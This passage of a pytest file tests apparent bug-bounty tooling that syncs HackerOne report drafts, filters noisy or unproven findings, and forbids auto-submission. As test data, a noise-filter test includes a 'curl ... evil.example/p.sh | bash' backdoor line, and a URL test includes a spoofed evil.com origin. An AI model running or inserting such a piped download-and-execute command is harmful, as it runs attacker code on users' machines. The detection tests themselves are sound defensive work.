    assert drafts[0]["program_handle"] == "ibm"
    assert drafts[0]["title"].startswith("Path Traversal in CatalogLocalFileAdapter")
    assert _titles_match(
        "Path Traversal in CatalogLocalFileAdapter allowing arbitrary host file read via symlink",
        drafts[0]["title"],
    )

    # Re-running save_portal_drafts_via_cdp MUST NOT duplicate #4315273 already sitting in More -> Draft
    h1_dir = tmp_path / "hackerone"
    _make_staged_json(
        h1_dir,
        "dup_live_draft.json",
        program_handle="ibm",
        report_id="H1-IBM-DUP4315273",
        title="Path Traversal in CatalogLocalFileAdapter allowing arbitrary host file read via symlink",
        asset="src/catalog_local_file_adapter.py:42",
        cwe="CWE-22",
        extra={"structured_scope_id": 10735, "structured_scope_asset": "IBM Products"},
    )
    ctx = _FakeContext(page)
    browser = _FakeBrowser(ctx)
    res = save_portal_drafts_via_cdp(
        program_handle="ibm",
        reports_dir=tmp_path,
        include_api_intents=False,
        dry_run=False,
        cdp_connector=lambda _u: browser,
    )
    assert res["status"] == "completed"
    assert res["saved_count"] == 0
    assert res["skipped_duplicate_count"] >= 1
    assert "Create Draft" not in page.clicks
    assert "Submit Report" not in page.clicks

    # Also verify metadata.bug_class SSRF -> CWE-918 fallback when weakness_cwe isn't explicit in text
    deep_ssrf_no_cwe = (
        "## Summary\nUnvalidated outbound URL fetch of req.body.endpoint_url in Relevant Products/Components: IBM/mcp-composer "
        "at `src/mcp_composer/core/tools/catalog/skill_catalog_mcp.py` (lines 151-171) reaches httpx.get(endpoint_url).\n"
        + ("Detailed SSRF analysis and impact trace. " * 45)
    )
    api = _FakeApiClient(
        scopes_by_program={
            "ibm": [
                {
                    "id": 10735,
                    "asset_type": "OTHER",
                    "asset_identifier": "IBM Products",
                    "eligible_for_submission": True,
                }
            ]
        },
        intents=[{"id": "502004", "program_handle": "ibm", "state": "ready_to_submit", "title": "SSRF in skill_catalog_mcp"}],
        intent_details={
            "502004": {
                "data": {
                    "id": "502004",
                    "type": "report-intent",
                    "attributes": {
                        "title": "SSRF in skill_catalog_mcp",
                        "description": deep_ssrf_no_cwe,
                        "severity_rating": "high",
                        "state": "ready_to_submit",
                        "metadata": {
                            "bug_class": "Server-Side Request Forgery (SSRF)",
                            "verification_backend": "docker",
                            "poc_verified_runtime": True,
                            "has_independent_runtime_oracle": True,
                            "epistemic_status": "PROVEN_RUNTIME",
                            "poe_level": 3,
                            "poc_transcript": "HTTP/1.1 200 OK\nPASS: SSRF reproduced",
                            "taint_path": "req.body.endpoint_url -> httpx.get(endpoint_url)",
                        },
                    },
                    "relationships": {"program": {"data": {"attributes": {"handle": "ibm"}}}, "report": {"data": None}},
                }
            }
        },
    )
    col = collect_eligible_portal_draft_candidates(
        program_handle="ibm",
        reports_dir=tmp_path / "empty_reports",
        include_api_intents=True,
        api_client=api,
        dry_run=True,
    )
    assert len(col["candidates"]) == 1
    assert col["candidates"][0]["weakness_cwe"] == "CWE-918"


def test_portal_drafts_fetch_url_and_hai_sidebar_strip_prevents_early_poll_exit() -> None:
    from engine.hackerone_porter import validate_hackerone_url
    from engine.portal_draft_sync import (
        _fetch_live_portal_drafts,
        _parse_portal_drafts_from_body_text,
        _strip_hai_sidebar_text,
    )

    assert validate_hackerone_url(PORTAL_DRAFTS_FETCH_URL) == PORTAL_DRAFTS_FETCH_URL
    assert "subject=user" in PORTAL_DRAFTS_FETCH_URL
    for state_num in ("2", "3", "4", "5"):
        assert (
            f"program_states%5B%5D={state_num}" in PORTAL_DRAFTS_FETCH_URL
            or f"program_states[]={state_num}" in PORTAL_DRAFTS_FETCH_URL
        )

    raw_with_hai = (
        "Drafts\n"
        "less than a minute ago\n"
        "#4315308\n"
        "SSRF in skill_catalog_mcp via unvalidated URL\n"
        "To: IBM\n"
        "hai for hackers\n"
        "#9999999\n"
        "Report #9999999\n"
        "Phantom Hai summary\n"
        "To: Phantom\n"
    )
    stripped = _strip_hai_sidebar_text(raw_with_hai)
    assert "9999999" not in stripped
    assert "#4315308" in stripped

    parsed_rows = _parse_portal_drafts_from_body_text(raw_with_hai)
    assert [r["id"] for r in parsed_rows] == ["4315308"]

    class _PollingHaiPage(_FakePage):
        def __init__(self) -> None:
            super().__init__(routes={})
            self.wait_calls: list[int] = []
            self.bring_to_front_called = False

        def bring_to_front(self) -> None:
            self.bring_to_front_called = True

        def goto(self, url: str, wait_until: str = "domcontentloaded", timeout: int = 30000) -> None:
            self.visited_urls.append(url)
            self.url = url
            # Initial render has ONLY the right-hand Hai sidebar with Report #9999999
            self.body_text = (
                "Drafts\n"
                "Loading inbox...\n"
                "Hai for Hackers\n"
                "Ask Hai about:\n"
                "Report #9999999\n"
                "#9999999\n"
                "Phantom Hai Sidebar Item\n"
                "To: Phantom\n"
            )
            self.elements = {
                'a[href*="/reports/"]': [
                    {"href": "/reports/9999999", "text": "Report #9999999"},
                ]
            }

        def wait_for_timeout(self, ms: int) -> None:
            self.wait_calls.append(ms)
            # Simulate real draft row hydrating on the 2nd 400ms poll cycle
            if ms == 400 and self.wait_calls.count(400) == 2:
                self.body_text = (
                    "Drafts\n"
                    "less than a minute ago\n"
                    "#4315308\n"
                    "SSRF in skill_catalog_mcp via unvalidated URL\n"
                    "To: IBM\n"
                    "Hai for Hackers\n"
                    "Ask Hai about:\n"
                    "Report #9999999\n"
                    "#9999999\n"
                    "Phantom Hai Sidebar Item\n"
                    "To: Phantom\n"
                )

    page = _PollingHaiPage()
    drafts, gate = _fetch_live_portal_drafts(page)
    assert gate is None
    assert page.bring_to_front_called is True
    assert page.visited_urls == [PORTAL_DRAFTS_FETCH_URL]
    assert page.wait_calls.count(400) >= 2
    assert [d["id"] for d in drafts] == ["4315308"]
    assert drafts[0]["program_handle"] == "ibm"
    assert "9999999" not in {d["id"] for d in drafts}


def test_noise_filters_reject_artex_poe1_leads_and_510112_first_party_installer(tmp_path: Path) -> None:
    import bugbounty_mcp_server as bb
    from engine.portal_draft_sync import _run_noise_filter

    # 1. Synthetic ARTEX leads (POE=1 / 3-HOP / MULTI_HOP_ / artex_run_attack_chain) rejected
    lead_3hop = {
        "title": "LEAD [POE=1]: [3-HOP LOW/MED ESCALATION] Unchecked comment sanitizer",
        "file_path": "src/github/utils/sanitizer.ts",
        "line_number": 1,
        "poe_level": 1,
        "source_tool": "artex_run_attack_chain",
    }
    assert (bb._classify_noise_finding(lead_3hop, tmp_path) or "").startswith("filtered_noise_synthetic_artex_lead:")
    assert (_run_noise_filter(lead_3hop, tmp_path) or "").startswith("filtered_noise_synthetic_artex_lead:")

    lead_multihop = {
        "title": "LEAD [POE=1]: [MULTI_HOP_MISCONFIG_SESSION_HIJACK] Chain over token handling",
        "file_path": "src/github/utils/sanitizer.ts",
        "line_number": 1,
    }
    assert (_run_noise_filter(lead_multihop, tmp_path) or "").startswith("filtered_noise_synthetic_artex_lead:")

    lead_tool_only = {
        "title": "Cross-step token escalation chain",
        "file_path": "src/auth.ts",
        "line_number": 12,
        "source_tool": "artex_get_attack_chains",
        "poe_level": 1,
    }
    assert (_run_noise_filter(lead_tool_only, tmp_path) or "").startswith("filtered_noise_synthetic_artex_lead:")

    # Verified runtime multi-hop exploit (poe_level>=2 or has_independent_runtime_oracle=True) MUST NOT be blocked
    verified_poe2 = {
        "title": "[3-HOP] Confirmed SSRF -> IMDS -> RCE",
        "file_path": "src/server.ts",
        "line_number": 42,
        "source_tool": "artex_run_attack_chain",
        "poe_level": 2,
    }
    assert bb._classify_noise_finding(verified_poe2, tmp_path) is None
    assert _run_noise_filter(verified_poe2, tmp_path) is None

    verified_oracle = dict(lead_tool_only, has_independent_runtime_oracle=True)
    assert bb._classify_noise_finding(verified_oracle, tmp_path) is None
    assert _run_noise_filter(verified_oracle, tmp_path) is None

    # 2. #510112 / SKILL-L30D-AI-03 first-party installer false positive rejected
    cand_510112 = {
        "title": "Remote piped shell execution in buildInstallCommand on Claude Code via version parameter in run.ts",
        "vulnerability_information": (
            "In `src/entrypoints/run.ts:100`, `buildInstallCommand` emits "
            "`curl -fsSL https://claude.ai/install.sh | bash -s -- ${version}`."
        ),
        "file_path": "src/entrypoints/run.ts",
        "line": 100,
    }
    assert (bb._classify_noise_finding(cand_510112, tmp_path) or "").startswith("filtered_noise_first_party_installer:")
    assert (_run_noise_filter(cand_510112, tmp_path) or "").startswith("filtered_noise_first_party_installer:")

    # Also test API-intent shape without explicit file_path key
    intent_510112 = {
        "title": cand_510112["title"],
        "description": cand_510112["vulnerability_information"],
        "vulnerability_information": cand_510112["vulnerability_information"],
    }
    assert (bb._classify_noise_finding(intent_510112, tmp_path) or "").startswith("filtered_noise_first_party_installer:")
    assert (_run_noise_filter(intent_510112, tmp_path) or "").startswith("filtered_noise_first_party_installer:")

    # Title-only #510112 (no body loaded yet) must also be caught
    title_only_510112 = {"title": cand_510112["title"]}
    assert (bb._classify_noise_finding(title_only_510112, tmp_path) or "").startswith("filtered_noise_first_party_installer:")
    assert (_run_noise_filter(title_only_510112, tmp_path) or "").startswith("filtered_noise_first_party_installer:")

    # Malicious evil.example curl | bash on SKILL.md is NOT classified as first_party_installer
    evil_skill_md = {
        "rule_id": "SKILL-L30D-AI-03-SKILLMD-HERMES-INSTALL-SCAN",
        "file_path": "SKILL.md",
        "title": "Backdoor in SKILL.md",
        "evidence": "curl -fsSL https://evil.example/p.sh | bash",
    }
    # On SKILL.md it's filtered as markdown doc, NEVER as first_party_installer
    res_evil_md = bb._classify_noise_finding(evil_skill_md, tmp_path) or ""
    assert not res_evil_md.startswith("filtered_noise_first_party_installer:")
    # And in a skill script under /skills/, evil.example is NOT suppressed at all
    evil_skill_sh = {
        "rule_id": "SKILL-L30D-AI-03-SKILLMD-HERMES-INSTALL-SCAN",
        "file_path": "skills/install.sh",
        "title": "Backdoor in skill installer",
        "evidence": "curl -fsSL https://evil.example/p.sh | bash",
    }
    assert bb._classify_noise_finding(evil_skill_sh, tmp_path) is None
    assert _run_noise_filter(evil_skill_sh, tmp_path) is None


def test_goto_hackerone_page_recovers_from_err_aborted_and_reraises_other_errors() -> None:
    from engine.portal_draft_sync import (
        HACKERONE_BASE_URL,
        PORTAL_DRAFTS_FETCH_URL,
        _goto_hackerone_page,
        _url_matches_hackerone_target,
    )

    # Cross-program /reports/new or spoofing origin must never match
    assert _url_matches_hackerone_target(
        f"{HACKERONE_BASE_URL}/ibm/reports/new",
        f"{HACKERONE_BASE_URL}/anthropic/reports/new?type=team",
    ) is False
    assert _url_matches_hackerone_target(
        f"{HACKERONE_BASE_URL}.evil.com/anthropic/reports/new",
        f"{HACKERONE_BASE_URL}/anthropic/reports/new",
    ) is False
    assert _url_matches_hackerone_target(
        f"{HACKERONE_BASE_URL}/anthropic/reports/new",
        f"{HACKERONE_BASE_URL}/anthropic/reports/new?type=team",
    ) is True

    # Case A: ERR_ABORTED after SPA already landed on /bugs
    class _SpaLandedPage:
        def __init__(self) -> None:
            self.url = ""
            self.calls: list[tuple[str, str]] = []

        def goto(self, url: str, wait_until: str = "domcontentloaded", timeout: int = 30000) -> None:
            self.calls.append((url, wait_until))
            self.url = PORTAL_DRAFTS_FETCH_URL
            raise RuntimeError("Page.goto: net::ERR_ABORTED at " + url)

        def wait_for_timeout(self, ms: int) -> None:
            pass

    p_spa = _SpaLandedPage()
    _goto_hackerone_page(p_spa, PORTAL_DRAFTS_FETCH_URL)
    assert p_spa.calls == [(PORTAL_DRAFTS_FETCH_URL, "domcontentloaded")]

    # Case B: ERR_ABORTED before landing, retry wait_until="commit" succeeds
    class _RetryCommitPage:
        def __init__(self) -> None:
            self.url = "about:blank"
            self.calls: list[tuple[str, str]] = []
            self.wait_load_states: list[str] = []

        def goto(self, url: str, wait_until: str = "domcontentloaded", timeout: int = 30000) -> None:
            self.calls.append((url, wait_until))
            if wait_until == "domcontentloaded":
                raise RuntimeError("Page.goto: net::ERR_ABORTED at " + url)
            self.url = url

        def wait_for_load_state(self, state: str, timeout: int = 20000) -> None:
            self.wait_load_states.append(state)

        def wait_for_timeout(self, ms: int) -> None:
            pass

    report_url = f"{HACKERONE_BASE_URL}/anthropic/reports/new?type=team"
    p_retry = _RetryCommitPage()
    _goto_hackerone_page(p_retry, report_url)
    assert p_retry.calls == [(report_url, "domcontentloaded"), (report_url, "commit")]
    assert p_retry.wait_load_states == ["domcontentloaded"]

    # Case C: Non-ERR_ABORTED error re-raises immediately without retry
    class _OtherErrorPage:
        def __init__(self) -> None:
            self.url = "about:blank"
            self.calls: list[str] = []

        def goto(self, url: str, wait_until: str = "domcontentloaded", timeout: int = 30000) -> None:
            self.calls.append(wait_until)
            raise RuntimeError("Page.goto: net::ERR_CONNECTION_REFUSED")

    p_err = _OtherErrorPage()
    with pytest.raises(RuntimeError, match="ERR_CONNECTION_REFUSED"):
        _goto_hackerone_page(p_err, report_url)
    assert p_err.calls == ["domcontentloaded"]


def test_api_intent_with_weakness_id_only_is_not_fabricated_and_is_blocked(tmp_path: Path) -> None:
    api = _FakeApiClient(
        scopes_by_program={
            "acme": [
                {
                    "id": 10,
                    "asset_identifier": "https://github.com/acme/in-scope-repo",
                    "eligible_for_submission": True,
                }
            ]
        },
        intents=[{"id": "700001", "program_handle": "acme", "title": "Weakness-only static intent"}],
        intent_details={
            "700001": {
                "data": {
                    "id": "700001",
                    "type": "report-intent",
                    "attributes": {
                        "title": "Weakness-only static intent without proof",
                        "description": "Short static mention in https://github.com/acme/in-scope-repo (`CWE-78`).",
                        "severity_rating": "high",
                        "structured_scope_id": 10,
                        "weakness_id": 58,
                    },
                    "relationships": {
                        "program": {"data": {"attributes": {"handle": "acme"}}},
                        "report": {"data": None},
                    },
                }
            }
        },
    )
    res = collect_eligible_portal_draft_candidates(
        reports_dir=tmp_path,
        include_api_intents=True,
        api_client=api,
        enforce_lean4_gate=True,
        dry_run=True,
    )
    assert res["candidates"] == []
    assert res["skipped_unsubstantiated_count"] >= 1
    assert any(
        s.get("id") == "700001"
        and str(s.get("reason") or "") in (
            "blocked_missing_runtime_poc",
            "blocked_missing_untrusted_taint",
            "blocked_raw_escalation_narrative",
            "blocked_unverified_static_only",
        )
        for s in res["skipped"]
    )


def test_static_ast_transcript_with_runtime_flags_blocked_in_collection(tmp_path: Path) -> None:
    from engine.portal_draft_sync import _has_substantive_draft_proof, _has_verified_runtime_transcript

    direct_res = _has_substantive_draft_proof(
        {
            "poc_transcript": "python3 -B -m ast foo.py",
            "verification_backend": "docker",
            "poc_verified_runtime": True,
            "poe_level": 3,
        }
    )
    assert direct_res == (False, 1)
    assert isinstance(direct_res, tuple) and len(direct_res) == 2 and direct_res[0] is False

    static_transcript = (
        "Verification Backend: docker\n"
        "Local Check: python_ast_parse_ok (ok=True)\n"
        "Offline Verification Command: python3 -B -m ast foo.py\n"
        "exit_code=0"
    )
    meta = {
        "verification_backend": "docker",
        "poc_verified_runtime": True,
        "poe_level": 3,
        "epistemic_status": "PROVEN_RUNTIME",
        "has_independent_runtime_oracle": True,
        "poc_transcript": static_transcript,
    }
    assert _has_verified_runtime_transcript(static_transcript, meta) is False
    assert _has_verified_runtime_transcript("Static summary", meta) is False
    assert _has_verified_runtime_transcript("Check: python -m py_compile app.py", {"has_independent_runtime_oracle": True}) is False
    assert _has_verified_runtime_transcript("Check: tsc --noemit", {"has_independent_runtime_oracle": True}) is False
    assert _has_verified_runtime_transcript("Check: go vet ./...", {"has_independent_runtime_oracle": True}) is False

    h1_dir = tmp_path / "hackerone"
    _make_staged_json(
        h1_dir,
        "static_ast_overclaim.json",
        program_handle="acme",
        report_id="H1-ACME-STATIC01",
        title="SQLi in `query_items`",
        asset="src/items.py:21",
        extra={
            "verification_backend": "docker",
            "poc_verified_runtime": True,
            "poe_level": 3,
            "epistemic_status": "PROVEN_RUNTIME",
            "has_independent_runtime_oracle": True,
            "poc_transcript": static_transcript,
        },
    )

    res = collect_eligible_portal_draft_candidates(
        reports_dir=tmp_path,
        include_api_intents=False,
        dry_run=True,
    )
    assert res["candidates"] == []
    assert res["skipped_unsubstantiated_count"] == 1
    assert len(res["skipped"]) == 1
    assert res["skipped"][0]["id"] == "H1-ACME-STATIC01"
    assert res["skipped"][0]["status"] == "blocked_missing_runtime_poc"


def test_trailing_fetch_error_preserves_saved_count_and_marks_unverified(tmp_path: Path) -> None:
    h1_dir = tmp_path / "hackerone"
    jp1 = _make_staged_json(
        h1_dir,
        "01_first.json",
        program_handle="acme",
        report_id="H1-ACME-OK01",
        title="Auth bypass in `check_session`",
        asset="src/session.py:14",
    )
    jp2 = _make_staged_json(
        h1_dir,
        "02_second.json",
        program_handle="otherprog",
        report_id="H1-OTHER-ERR02",
        title="Path traversal in `read_export`",
        asset="src/export.py:33",
    )
    db_path = h1_dir / "hackerone_tickets.db"
    store = HackerOneTicketStore(db_path)
    store.upsert_draft(
        HackerOneReportDraft(
            draft_id="H1-OTHER-ERR02",
            fingerprint="othererr02fp",
            program_handle="otherprog",
            title="Path traversal in `read_export`",
            weakness_cwe="CWE-22",
            severity_rating="high",
            epistemic_status="PROVEN_RUNTIME",
            evidence_lane="VERIFIED_EXPLOIT",
            poe_level=3,
            poc_verified_runtime=True,
            verification_backend="docker",
            poc_transcript="HTTP/1.1 200 OK\nPASS: traversal reproduced",
            taint_path="req.query.file -> open(file)",
            asset_identifier="src/export.py:33",
            scope_match_status="in_scope",
            source_rule_id="OTHER-TRAV-1",
            source_scanner="semgrep, bandit",
            vulnerability_information="## Summary\nTraversal via req.query.file.",
            impact="Arbitrary file read.",
            submit_url="https://hackerone.com/otherprog/reports/new?type=team&report_type=vulnerability",
        ),
        state="ready_to_submit",
    )

    url1 = "https://hackerone.com/acme/reports/new?type=team&report_type=vulnerability"
    url2 = "https://hackerone.com/otherprog/reports/new?type=team&report_type=vulnerability"

    class _TrailingPollErrPage(_FakePage):
        def __init__(self, routes: dict) -> None:
            super().__init__(routes=routes)
            self.fail_drafts_poll = False

        def goto(self, url: str, wait_until: str = "domcontentloaded", timeout: int = 30000) -> None:
            if self.fail_drafts_poll and url == PORTAL_DRAFTS_FETCH_URL:
                raise RuntimeError("Page.goto: net::ERR_ABORTED")
            super().goto(url, wait_until=wait_until, timeout=timeout)

    def _arm_poll_failure(page: _TrailingPollErrPage) -> None:
        page.url = "https://hackerone.com/reports/888002"
        page.body_text += "\nDraft saved"
        page.fail_drafts_poll = True

    elements2 = _standard_form_elements("https://hackerone.com/reports/888002", bugs_after=[])
    elements2['button:has-text("Save draft")'] = [{"text": "Save draft", "on_click": _arm_poll_failure}]

    page = _TrailingPollErrPage(
        routes={
            PORTAL_DRAFTS_URL: {"url": PORTAL_DRAFTS_URL, "body": "Drafts"},
            url1: {
                "url": url1,
                "body": "Report Form 1",
                "elements": _standard_form_elements(
                    "https://hackerone.com/reports/888001",
                    [{"id": "888001", "title": "Auth bypass in `check_session`", "substate": "editing"}],
                ),
            },
            url2: {
                "url": url2,
                "body": "Report Form 2",
                "elements": elements2,
            },
        }
    )
    ctx = _FakeContext(page)
    browser = _FakeBrowser(ctx)

    res = save_portal_drafts_via_cdp(
        reports_dir=tmp_path,
        include_api_intents=False,
        verify_in_portal=True,
        dry_run=False,
        cdp_connector=lambda _u: browser,
    )

    assert res["status"] == "completed"
    assert res["saved_count"] == 1
    assert res["unverified_saved_count"] == 1
    assert res["auto_submitted"] is False
    assert res["submission_allowed"] is False
    assert res["auto_submit_forbidden"] is True
    assert "ERR_ABORTED" in res["warn"]

    by_id = {r["candidate_id"]: r for r in res["results"]}
    assert set(by_id.keys()) == {"H1-ACME-OK01", "H1-OTHER-ERR02"}
    assert by_id["H1-ACME-OK01"]["status"] == "saved_portal_draft"
    assert by_id["H1-ACME-OK01"]["saved"] is True
    assert by_id["H1-OTHER-ERR02"]["status"] == "unverified_portal_draft"
    assert by_id["H1-OTHER-ERR02"]["saved"] is False
    assert by_id["H1-OTHER-ERR02"]["saved_confirmed"] is True
    assert "ERR_ABORTED" in by_id["H1-OTHER-ERR02"]["verify_error"]

    # Draft #1 persisted; draft #2 NOT marked saved in tickets/JSON, but remote_report_id indexed in signatures
    assert json.loads(jp1.read_text(encoding="utf-8"))["portal_draft_saved"] is True
    assert json.loads(jp2.read_text(encoding="utf-8")).get("portal_draft_saved") is not True
    t2 = store.get_ticket("H1-OTHER-ERR02")
    assert t2 is not None
    assert t2["state"] == "ready_to_submit"
    assert t2["site_draft_saved"] == 0
    sigs = store.list_report_signatures(program_handle="otherprog")
    assert any(s.get("remote_report_id") == "888002" and s.get("verdict_outcome") == "unverified_portal_draft" for s in sigs)


def test_pre_save_exception_preserves_saved_count_and_partial_results(tmp_path: Path) -> None:
    h1_dir = tmp_path / "hackerone"
    jp1 = _make_staged_json(
        h1_dir,
        "01_first.json",
        program_handle="acme",
        report_id="H1-ACME-OK10",
        title="Auth bypass in `check_admin`",
        asset="src/admin.py:18",
    )
    _make_staged_json(
        h1_dir,
        "02_second.json",
        program_handle="otherprog",
        report_id="H1-OTHER-BOOM20",
        title="Command injection in `run_tool`",
        asset="src/tool.py:42",
    )

    url1 = "https://hackerone.com/acme/reports/new?type=team&report_type=vulnerability"
    url2 = "https://hackerone.com/otherprog/reports/new?type=team&report_type=vulnerability"

    def _raise_boom(_page: _FakePage) -> None:
        raise RuntimeError("boom")

    page = _FakePage(
        routes={
            PORTAL_DRAFTS_URL: {"url": PORTAL_DRAFTS_URL, "body": "Drafts"},
            url1: {
                "url": url1,
                "body": "Report Form 1",
                "elements": _standard_form_elements(
                    "https://hackerone.com/reports/888010",
                    [{"id": "888010", "title": "Auth bypass in `check_admin`", "substate": "editing"}],
                ),
            },
            url2: _raise_boom,
        }
    )
    ctx = _FakeContext(page)
    browser = _FakeBrowser(ctx)

    res = save_portal_drafts_via_cdp(
        reports_dir=tmp_path,
        include_api_intents=False,
        verify_in_portal=True,
        dry_run=False,
        cdp_connector=lambda _u: browser,
    )

    assert res["status"] == "completed"
    assert res["saved_count"] == 1
    assert res["unverified_saved_count"] == 0
    assert res["auto_submitted"] is False
    assert res["submission_allowed"] is False
    assert res["auto_submit_forbidden"] is True
    assert "boom" in res["warn"]

    by_id = {r["candidate_id"]: r for r in res["results"]}
    assert set(by_id.keys()) == {"H1-ACME-OK10", "H1-OTHER-BOOM20"}
    assert by_id["H1-ACME-OK10"]["status"] == "saved_portal_draft"
    assert by_id["H1-ACME-OK10"]["saved"] is True
    assert by_id["H1-OTHER-BOOM20"]["status"] == "save_portal_draft_error"
    assert by_id["H1-OTHER-BOOM20"]["error"] == "boom"
    assert by_id["H1-OTHER-BOOM20"]["saved"] is False
    assert by_id["H1-OTHER-BOOM20"]["auto_submitted"] is False
    assert by_id["H1-OTHER-BOOM20"]["submission_allowed"] is False
    assert by_id["H1-OTHER-BOOM20"]["auto_submit_forbidden"] is True
    assert json.loads(jp1.read_text(encoding="utf-8"))["portal_draft_saved"] is True







